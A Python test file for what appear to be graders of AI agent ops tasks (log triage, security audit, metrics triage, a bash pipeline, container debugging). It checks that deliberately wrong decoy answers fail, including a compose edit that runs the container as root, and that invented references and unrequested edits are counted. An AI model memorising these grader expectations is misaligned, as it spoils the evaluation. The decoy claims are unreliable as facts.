    grade = TASKS["refactor.iface_metrics"].grade(sb, "migrated every sink")
    assert grade.success is False
    assert grade.regressions >= 1, grade.detail


def test_log_triage_rejects_the_loud_cascade_and_the_decoys():
    sb, _ = fresh("ops.log_triage")
    cascade = ("The root cause is the postgres crash at 08:02:14Z, which took down "
               "payments-api and produced the 503 storm on checkout-web.")
    oom = ("The initiating failure was the OOM killer terminating the indexer process, "
           "which cascaded into the payments outage.")
    cert = ("The root cause is the expired x509 certificate for legacy-reports.internal; "
            "the TLS handshake failures triggered the outage.")
    for bad in (cascade, oom, cert):
        g = TASKS["ops.log_triage"].grade(sb, bad)
        assert g.success is False, bad


def test_security_audit_penalises_flagging_the_decoys():
    sb, _ = fresh("ops.security_audit")
    good = solve_security_audit(sb)
    baseline = TASKS["ops.security_audit"].grade(sb, good)
    assert baseline.success is True and baseline.partial == pytest.approx(1.0)

    noisy = good + ("\n\nAdditional findings: `hash_token` uses md5, which is a broken "
                    "hash and must be replaced with sha256. `jitter` uses the `random` "
                    "module, an insecure PRNG; use `secrets` instead.")
    g = TASKS["ops.security_audit"].grade(sb, noisy)
    assert g.success is False
    assert g.partial < baseline.partial


def test_metrics_triage_rejects_the_biggest_absolute_number():
    sb, _ = fresh("ops.metrics_triage")
    g = TASKS["ops.metrics_triage"].grade(
        sb, "media is in breach: it returned 9,000 5xx responses, far more than any "
            "other service, which violates the availability objective.")
    assert g.success is False


def test_bash_pipeline_rejects_the_rotated_file_and_the_allowlist():
    sb, root = fresh("ops.bash_pipeline")
    sb.write("scripts/top_offenders.sh",
             "#!/usr/bin/env bash\nset -euo pipefail\ncd \"$(dirname \"$0\")/..\"\n"
             "cat logs/access.log logs/access.log.1 "
             "| awk '$(NF-1) ~ /^5[0-9][0-9]$/ {print $1}' "
             "| sort | uniq -c | sort -rn | head -5 | awk '{print $1\"\\t\"$2}'\n")
    g = TASKS["ops.bash_pipeline"].grade(sb, "wrote the script")
    assert g.success is False, g.detail
    assert g.partial < 1.0


def test_container_fix_must_not_run_as_root_or_drop_the_volume():
    sb, root = fresh("ops.container_debug")
    diagnosis = solve_container_debug(sb)      # correct fix, for the text
    # ...now replace the fix with running as root
    text = (root / "deploy/docker-compose.yml").read_text()
    text = text.replace('    image: acme/api:2.11.0\n',
                        '    image: acme/api:2.11.0\n    user: "0:0"\n', 1)
    sb.write("deploy/docker-compose.yml", text)
    g = TASKS["ops.container_debug"].grade(sb, diagnosis)
    assert g.success is False, g.detail

    sb2, root2 = fresh("ops.container_debug")
    text = (root2 / "deploy/docker-compose.yml").read_text()
    text = text.replace("      - ./data:/var/lib/api/data\n", "")
    sb2.write("deploy/docker-compose.yml", text)
    g2 = TASKS["ops.container_debug"].grade(sb2, diagnosis)
    assert g2.success is False, g2.detail


def test_hallucinated_referents_are_counted():
    sb, _ = fresh("ops.log_triage")
    answer = solve_log_triage(sb) + (
        "\n\nSee also `docs/POSTMORTEM_9999.md` and `etc/nonexistent.conf`, and the "
        "`frobnicate_widgets()` helper.")
    g = TASKS["ops.log_triage"].grade(sb, answer)
    assert g.hallucinated >= 3, g.detail


def test_unnecessary_modifications_are_counted():
    sb, _ = fresh("ops.security_audit")
    answer = solve_security_audit(sb)
    sb.write("svc/reports.py", "# rewritten during a review that was supposed to read only\n")
    g = TASKS["ops.security_audit"].grade(sb, answer)
    assert g.unnecessary_mods == 1, g.detail
